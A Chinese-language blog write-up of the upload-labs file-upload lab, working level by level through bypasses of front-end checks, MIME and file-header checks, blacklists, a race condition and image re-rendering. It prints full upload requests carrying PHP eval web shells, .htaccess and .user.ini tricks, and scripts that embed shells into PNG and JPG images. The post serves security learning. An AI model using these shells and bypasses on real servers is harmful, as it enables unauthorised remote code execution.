---
title: "upload-labs 文件上传靶场通关笔记"
capitalize_titles: false
date: 2025-10-05T17:09:26+08:00
draft: false
description: "upload-labs 文件上传靶场逐关笔记：前端校验、MIME、文件头、黑名单、条件竞争、二次渲染等绕过手法"
categories: ["学习笔记"]
tags: ["文件上传", "upload-labs", "Web安全"]
---

实验环境：https://github.com/sqlsec/upload-labs-docker#

## 前端校验

```html
<script>
function checkfilesuffix()
{
    var file=document.getElementsByName('file')[0]['value'];
    if(file==""||file==null)
    {
        swal("请添加上传文件", "", "error");
        return false;
    }
    else
    {
        var whitelist=new Array(".jpg",".png",".gif",".jpeg");
        var file_suffix=file.substring(file.lastIndexOf("."));
        if(whitelist.indexOf(file_suffix) == -1)
        {
            swal("只允许上传图片类型的文件!", "", "error");
            return false;
        }
    }
}

function error(){
    swal("上传失败", "", "error");
}
</script>
```

在浏览器前端，查看文件上传的后缀，只能上传白名单有的。

### **方法1（禁用js）**

![image-20251005171730475](guoguang-upload-labs/image-20251005171730475.png)

打开开发者工具，右上角有一个设置点击进去。

![image-20251005171841163](guoguang-upload-labs/image-20251005171841163.png)

偏好设置->调试程序->停用javascript。

这样我们就可以上传php后缀的文件。

这种方法不是很好，当网站还有其他javascript写的功能时，可能导致这些功能无法使用。

### **方法2（bp改包）**

将我们要上传的木马文件由php修改为png，上传并进行抓包。

![image-20251005173216746](guoguang-upload-labs/image-20251005173216746.png)

将filename="1.png"修改为1.php；接着发包，我们就可以上传成功。

### **方法3（前端调试）** 

打开开发者工具，进入源码，设置断点：

![image-20251005173441198](guoguang-upload-labs/image-20251005173441198.png)

选择1.php文件，并进行上传。

![image-20251005174106944](guoguang-upload-labs/image-20251005174106944.png)

在作用域里，我们可以看到whitelist，进入控制台，修改whitelist。

![image-20251005174308390](guoguang-upload-labs/image-20251005174308390.png)

点击继续执行脚本即可。

![image-20251005174355096](guoguang-upload-labs/image-20251005174355096.png)

### **方法4（bp 抓包修改返回包内容）**

打开bp，进行抓包，点击右键，设置拦截请求：

![image-20251005180850908](guoguang-upload-labs/image-20251005180850908.png)

放行，修改响应包内容：

![image-20251005181044031](guoguang-upload-labs/image-20251005181044031.png)

右下角，我在whitelist 添加了.php后缀的。

接着放行，放行后，在源码中就可以看到我们添加的.php，我们上传php文件即可。

### **额外的知识点：bp 拦截第三方js包**

如果不是将js代码嵌套在html文件中，而是使用script标签的src属性包含整个js文件，可以使用如下方法进行修改：

进入 burpsuite 的 代理设置，翻找：

![image-20251005175030846](guoguang-upload-labs/image-20251005175030846.png)

删除文件扩展名里面的js:

![image-20251005175255191](guoguang-upload-labs/image-20251005175255191.png)

进入浏览器，打开代理，Ctrl+Shift+R （清除缓存重新加载）。

放行一次后，就会抓包第三方JS包

![image-20251005183259581](guoguang-upload-labs/image-20251005183259581.png)

接着按bp修改返回包内容即可。

## 配置文件解析

### .user.ini文件

.user.ini 是目录级配置文件，其能生效的前提：

1. API : FastCGI 或 CGI
2. 当前目录有可执行的php文件

```ini
auto_prepend_file=1.png
; 执行php文件前，进行包含
auto_append_file=1.png
; 执行php文件后，进行包含
```

.user.ini 并非实时生效，PHP会对其内容进行缓存，缓存时间受php.ini的user_ini.cache_ttl参数的控制，默认为300s，即五分钟。

php.ini 的 user_ini.filename 默认为 .user.ini ,如果不是 .user.in ，就不会解析我们上传的 .user.ini 文件。

.user.ini 是php 颁布的，并非nginx服务器或apache服务器的。

### .htaccess 文件

.htaccess 是 Apache服务器的一个配置文件，负责相关目录下的网页配置。通过htaccess文件，可以帮我们实现网页301重定向、自定义404错误页面、改变文件扩展名、允许/阻止特定的用户或目录的访问、禁止目录列表、配置默认文档等功能。

这道题我们利用的是.htaccess 改变文件扩展名的功能。

```http
POST / HTTP/1.1
Host: 192.168.42.131:30002
Content-Length: 332
Cache-Control: max-age=0
Origin: http://192.168.42.131:30002
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarytS7AaxRnje7bgFSC
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.42.131:30002/
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7
Connection: keep-alive

------WebKitFormBoundarytS7AaxRnje7bgFSC
Content-Disposition: form-data; name="file"; filename=".htaccess"
Content-Type: application/octet-stream

AddType application/x-httpd-php .png
------WebKitFormBoundarytS7AaxRnje7bgFSC
Content-Disposition: form-data; name="submit"

Upload
------WebKitFormBoundarytS7AaxRnje7bgFSC--
```

这是我们上传的.htaccess文件。

无法上传php文件，它检验了文件后缀。

```http
POST / HTTP/1.1
Host: 192.168.42.131:30002
Content-Length: 323
Cache-Control: max-age=0
Origin: http://192.168.42.131:30002
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarytS7AaxRnje7bgFSC
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.42.131:30002/
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7
Connection: keep-alive

------WebKitFormBoundarytS7AaxRnje7bgFSC
Content-Disposition: form-data; name="file"; filename="1.png"
Content-Type: application/octet-stream

<?php eval($_REQUEST['zy']); ?>
------WebKitFormBoundarytS7AaxRnje7bgFSC
Content-Disposition: form-data; name="submit"

Upload
------WebKitFormBoundarytS7AaxRnje7bgFSC--
```

访问upload/1.png即可。

![image-20251006120120006](guoguang-upload-labs/image-20251006120120006.png)

可以解析。**（.htaccess 是 apache 独有的）**

## MIME 

MIME ： 媒体类型，是一种标准，用来表示文档、文件或字节流的性质和格式。

组成： 由类型与子类型两个字符串用 '/' 分隔而组成。不允许中间存在空格。`（type/subtype）`type 表示总的类型，subtype 细分后的每个类型。 

**MIME 对大小写不敏感，传统写法为小写**

经过测试，发现只过滤了Content-Type 的类型。

这是payload：

```http
POST / HTTP/1.1
Host: 192.168.42.131:30003
Content-Length: 308
Cache-Control: max-age=0
Origin: http://192.168.42.131:30003
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryjWrdauNPNrLbf6bd
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.42.131:30003/
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7
Connection: keep-alive

------WebKitFormBoundaryjWrdauNPNrLbf6bd
Content-Disposition: form-data; name="file"; filename="1.php"
Content-Type: image/png  // -----这里-----

<?php eval($_REQUEST['zy']); ?>
------WebKitFormBoundaryjWrdauNPNrLbf6bd
Content-Disposition: form-data; name="submit"

Upload
------WebKitFormBoundaryjWrdauNPNrLbf6bd--
```

## 文件头过滤

制作图片马的方法如下：

```bash
# 同一个目录下，必须有一个图片和木马
# linux
cat 1.php 1.jpg > shell.jpg

echo "<?php eval($_REQUEST[1]); ?>" >> 1.jpg

cat 1.php >> 1.jpg
# window
copy 1.php/a+1.jpg/b shell.jpg
# /b 表示二进制
# /a 表示文本
```

只限制了文件头，和MIME 类型，根据上面制作图片马的方法，制作图片马后，上传，抓包，并将后缀修改为.php后缀，再发包，就上传成功了，上传成功后访问就可以。

![image-20251006132406911](guoguang-upload-labs/image-20251006132406911.png)

结果如下：

![image-20251006132853092](guoguang-upload-labs/image-20251006132853092.png)

## 代码缺陷漏洞

### 漏洞1

![img](guoguang-upload-labs/replace.png)

这是一个黑名单，如果在这黑名单里，将会被替换为空`（str_ireplace不区分大小写，这意味着大写和小写都会被替换掉）`。

绕过方法：

```bash
pphphp -> php
# 中间的php 会被删除。
```

```http
POST / HTTP/1.1
Host: 192.168.42.131:30005
Content-Length: 323
Cache-Control: max-age=0
Origin: http://192.168.42.131:30005
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryaqNx0knKNljkd28i
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.42.131:30005/
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7
Connection: keep-alive

------WebKitFormBoundaryaqNx0knKNljkd28i
Content-Disposition: form-data; name="file"; filename="1.pphphp"
Content-Type: application/octet-stream

<?php eval($_POST['zy']); ?>
------WebKitFormBoundaryaqNx0knKNljkd28i
Content-Disposition: form-data; name="submit"

Upload
------WebKitFormBoundaryaqNx0knKNljkd28i--
```

![image-20251006134527860](guoguang-upload-labs/image-20251006134527860.png)

### 漏洞2

**在linux中，严格区分大小写，在windows中，不严格区分大小写**

![img](guoguang-upload-labs/head4.png)

与上一题不同的是，如果上传的文件名中出现了黑名单中的后缀名，将会被替换为空格，str_replace区分大小写。

绕过方法：

```
PHP (不会被检测到)
```

```http
POST / HTTP/1.1
Host: 192.168.42.131:30006
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundarya78db1c75bd8dd98f7deac40feb7731c
Content-Length: 365
Origin: http://192.168.42.131:30006
Sec-GPC: 1
Connection: keep-alive
Referer: http://192.168.42.131:30006/
Upgrade-Insecure-Requests: 1
Idempotency-Key: "3474649737443534613"
Priority: u=0, i

------geckoformboundarya78db1c75bd8dd98f7deac40feb7731c
Content-Disposition: form-data; name="file"; filename="1.PHP"
Content-Type: application/octet-stream

<?php eval($_POST['zy']); ?>
------geckoformboundarya78db1c75bd8dd98f7deac40feb7731c
Content-Disposition: form-data; name="submit"

Upload
------geckoformboundarya78db1c75bd8dd98f7deac40feb7731c--
```

由于这是linux系统，严格区分大小写，如果是在windows系统中，确实是可以访问的。

## 黑名单缺陷

![img](guoguang-upload-labs/head3.png)

对于以上的后缀是可以被解析的。

![image-20251007093208356](guoguang-upload-labs/image-20251007093208356.png)



不允许上传这些后缀的文件，我们可以上传phtml 、pht、php4、php5、php3后缀的。

```http
POST / HTTP/1.1
Host: 192.168.42.131:30009
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
Referer: http://192.168.42.131:30009/
Content-Type: multipart/form-data; boundary=----geckoformboundary5b63f7adf63255b7c9b2dd5fc2e9a75e
Content-Length: 367
Origin: http://192.168.42.131:30009
Sec-GPC: 1
Connection: keep-alive
Upgrade-Insecure-Requests: 1
Idempotency-Key: "7402952092044877286"
Priority: u=0, i

------geckoformboundary5b63f7adf63255b7c9b2dd5fc2e9a75e
Content-Disposition: form-data; name="file"; filename="1.phtml"
Content-Type: application/octet-stream

<?php eval($_REQUEST[1]); ?>
------geckoformboundary5b63f7adf63255b7c9b2dd5fc2e9a75e
Content-Disposition: form-data; name="submit"

Upload
------geckoformboundary5b63f7adf63255b7c9b2dd5fc2e9a75e--
```

黑名单的缺陷：无法完全过滤，会有遗漏的。

## 条件竞争

![img](guoguang-upload-labs/head2.png)

从源码可以看到，先进行了文件上传，上传完后，检测后缀是否在白名单内，如果在白名单内，则重命名文件，不在白名单内，删除文件。

我们可以先上传一个母马：

```php
<?php fwrite(fopen('foal.php','w'),'<?php eval(\$REQUEST[1]); ?>'); ?>  
 <?php // \的目的防止第一次执行php文件时，将$符当做变量前缀 ?>
```

上传成功后，我们访问这个母马，服务器解析并运行后，会生成子马，这个子马并不会被删除，我们就可以执行命令了。

依旧先进行抓包，并发到Intruder模式下，分为两个模式，一个模式专门上传文件，一个模式专门访问母马。

模式1：

![image-20251006220540893](guoguang-upload-labs/image-20251006220540893.png)

模式2：

![image-20251006220604911](guoguang-upload-labs/image-20251006220604911.png)

开启爆破后，过一段时间，我们访问foal.php 就可以看到，确实有这个文件了。

![image-20251006220758728](guoguang-upload-labs/image-20251006220758728.png)

## 二次渲染

![img](guoguang-upload-labs/head1.png)

php中用于二次渲染的函数有这三个，分别是imagecreatefromjpeg、imagecreatefrompng、imagecreatefromgif。

二次渲染后，我们上传的图片马，含木马的地方可能会被删除。

### gif 

这里我先在upload-labs里面尝试的，国光的靶场感觉这里有些问题。

尝试了好长时间，还是没有弄好，😭😭😭😭😭。

![5d2aa57e5bb1e20848](guoguang-upload-labs/5d2aa57e5bb1e20848.gif)

这个是原文件，上传后，我们将二次渲染后的文件下载下来，然后在010editor里面比较，点击这个是进行比较的：

![image-20251007123720774](guoguang-upload-labs/image-20251007123720774.png)

我先在靠后的位置（两个图片相同的地方）修改，修改好后上传，再将二次渲染后的图片下载下来。

![image-20251007124359749](guoguang-upload-labs/image-20251007124359749.png)

进行对比，发现我们的马还是被修改了，这下靠前一些修改。

![image-20251007124653136](guoguang-upload-labs/image-20251007124653136.png)

上传文件，下载二次渲染后的图片。

![image-20251007124811251](guoguang-upload-labs/image-20251007124811251.png)

可以看到这下并没有被修改，我们试着包含一下。

无法包含，😭😭😭。

太玄学了，方法就是这样的，多试几次就可以。

![439086926](guoguang-upload-labs/439086926.gif)

这个是一次成功的案例，post传参，密码为1。

![image-20251007125902663](guoguang-upload-labs/image-20251007125902663.png)

**总结**：gif 图片的特点是无损，二次渲染后，图片的质量几乎没有损失。先上传图片，将二次渲染后的图片保存下来，比较文件，修改相同部分的，写入一句话木马，上传就可以。

![16036176592096](guoguang-upload-labs/16036176592096.gif)

这个图片成功率高一些。

### png   

#### 将数据写入IDAT数据块

```php
<?php
$p = array(0xa3, 0x9f, 0x67, 0xf7, 0x0e, 0x93, 0x1b, 0x23,
           0xbe, 0x2c, 0x8a, 0xd0, 0x80, 0xf9, 0xe1, 0xae,
           0x22, 0xf6, 0xd9, 0x43, 0x5d, 0xfb, 0xae, 0xcc,
           0x5a, 0x01, 0xdc, 0x5a, 0x01, 0xdc, 0xa3, 0x9f,
           0x67, 0xa5, 0xbe, 0x5f, 0x76, 0x74, 0x5a, 0x4c,
           0xa1, 0x3f, 0x7a, 0xbf, 0x30, 0x6b, 0x88, 0x2d,
           0x60, 0x65, 0x7d, 0x52, 0x9d, 0xad, 0x88, 0xa1,
           0x66, 0x44, 0x50, 0x33);
           
$img = imagecreatetruecolor(32, 32);
 
for ($y = 0; $y < sizeof($p); $y += 3) {
   $r = $p[$y];
   $g = $p[$y+1];
   $b = $p[$y+2];
   $color = imagecolorallocate($img, $r, $g, $b);
   imagesetpixel($img, round($y / 3), 0, $color);
}
 
imagepng($img,'1.png');  //要修改的图片的路径
 
/* 木马内容
<?$_GET[0]($_POST[1]);?>
 */ 
?>
```

运行此脚本，就可以生成一个图片马，这个图片马二次渲染后，马不会被删除。

### jpg

```php
<?php
    /*
    The algorithm of injecting the payload into the JPG image, which will keep unchanged after transformations caused by PHP functions imagecopyresized() and imagecopyresampled().
    It is necessary that the size and quality of the initial image are the same as those of the processed image.
    1) Upload an arbitrary image via secured files upload script
    2) Save the processed image and launch:
    jpg_payload.php <jpg_name.jpg>
    In case of successful injection you will get a specially crafted image, which should be uploaded again.
    Since the most straightforward injection method is used, the following problems can occur:
    1) After the second processing the injected data may become partially corrupted.
    2) The jpg_payload.php script outputs "Something's wrong".
    If this happens, try to change the payload (e.g. add some symbols at the beginning) or try another initial image.
    Sergey Bobrov @Black2Fan.
    See also:
    https://www.idontplaydarts.com/2012/06/encoding-web-shells-in-png-idat-chunks/
    */
		
    $miniPayload = "<?=eval(\$_POST[1]);?>"; //注意$转义
 
 
    if(!extension_loaded('gd') || !function_exists('imagecreatefromjpeg')) {
        die('php-gd is not installed');
    }
 
    if(!isset($argv[1])) {
        die('php jpg_payload.php <jpg_name.jpg>');
    }
 
    set_error_handler("custom_error_handler");
 
    for($pad = 0; $pad < 1024; $pad++) {
        $nullbytePayloadSize = $pad;
        $dis = new DataInputStream($argv[1]);
        $outStream = file_get_contents($argv[1]);
        $extraBytes = 0;
        $correctImage = TRUE;
 
        if($dis->readShort() != 0xFFD8) {
            die('Incorrect SOI marker');
        }
 
        while((!$dis->eof()) && ($dis->readByte() == 0xFF)) {
            $marker = $dis->readByte();
            $size = $dis->readShort() - 2;
            $dis->skip($size);
            if($marker === 0xDA) {
                $startPos = $dis->seek();
                $outStreamTmp = 
                    substr($outStream, 0, $startPos) . 
                    $miniPayload . 
                    str_repeat("\0",$nullbytePayloadSize) . 
                    substr($outStream, $startPos);
                checkImage('_'.$argv[1], $outStreamTmp, TRUE);
                if($extraBytes !== 0) {
                    while((!$dis->eof())) {
                        if($dis->readByte() === 0xFF) {
                            if($dis->readByte !== 0x00) {
                                break;
                            }
                        }
                    }
                    $stopPos = $dis->seek() - 2;
                    $imageStreamSize = $stopPos - $startPos;
                    $outStream = 
                        substr($outStream, 0, $startPos) . 
                        $miniPayload . 
                        substr(
                            str_repeat("\0",$nullbytePayloadSize).
                                substr($outStream, $startPos, $imageStreamSize),
                            0,
                            $nullbytePayloadSize+$imageStreamSize-$extraBytes) . 
                                substr($outStream, $stopPos);
                } elseif($correctImage) {
                    $outStream = $outStreamTmp;
                } else {
                    break;
                }
                if(checkImage('payload_'.$argv[1], $outStream)) {
                    die('Success!');
                } else {
                    break;
                }
            }
        }
    }
    unlink('payload_'.$argv[1]);
    die('Something\'s wrong');
 
    function checkImage($filename, $data, $unlink = FALSE) {
        global $correctImage;
        file_put_contents($filename, $data);
        $correctImage = TRUE;
        imagecreatefromjpeg($filename);
        if($unlink)
            unlink($filename);
        return $correctImage;
    }
 
    function custom_error_handler($errno, $errstr, $errfile, $errline) {
        global $extraBytes, $correctImage;
        $correctImage = FALSE;
        if(preg_match('/(\d+) extraneous bytes before marker/', $errstr, $m)) {
            if(isset($m[1])) {
                $extraBytes = (int)$m[1];
            }
        }
    }
 
    class DataInputStream {
        private $binData;
        private $order;
        private $size;
 
        public function __construct($filename, $order = false, $fromString = false) {
            $this->binData = '';
            $this->order = $order;
            if(!$fromString) {
                if(!file_exists($filename) || !is_file($filename))
                    die('File not exists ['.$filename.']');
                $this->binData = file_get_contents($filename);
            } else {
                $this->binData = $filename;
            }
            $this->size = strlen($this->binData);
        }
 
        public function seek() {
            return ($this->size - strlen($this->binData));
        }
 
        public function skip($skip) {
            $this->binData = substr($this->binData, $skip);
        }
 
        public function readByte() {
            if($this->eof()) {
                die('End Of File');
            }
            $byte = substr($this->binData, 0, 1);
            $this->binData = substr($this->binData, 1);
            return ord($byte);
        }
 
        public function readShort() {
            if(strlen($this->binData) < 2) {
                die('End Of File');
            }
            $short = substr($this->binData, 0, 2);
            $this->binData = substr($this->binData, 2);
            if($this->order) {
                $short = (ord($short[1]) << 8) + ord($short[0]);
            } else {
                $short = (ord($short[0]) << 8) + ord($short[1]);
            }
            return $short;
        }
 
        public function eof() {
            return !$this->binData||(strlen($this->binData) === 0);
        }
    }
?>
```

准备一张图片。

![jpg](guoguang-upload-labs/jpg.jpg)

上传后，将二次渲染的图片保存。

```bash
php jpg_payload.php 2.jpg
```

上传脚本生成的图片即可。

![payload_643126160](guoguang-upload-labs/payload_643126160.jpg)

## getimagesize函数的缺陷

.htaccess 文件如果设置宽和高，就可以绕过getimagesize函数。

这是.htaccess 文件：

```c
#define width 1337
#define height 1337
AddType application/x-httpd-php .png
```

这是测试的代码：

```php
<?php
var_dump(file_exists('php'));
```

![image-20251008210406594](guoguang-upload-labs/image-20251008210406594.png)

确实返回true。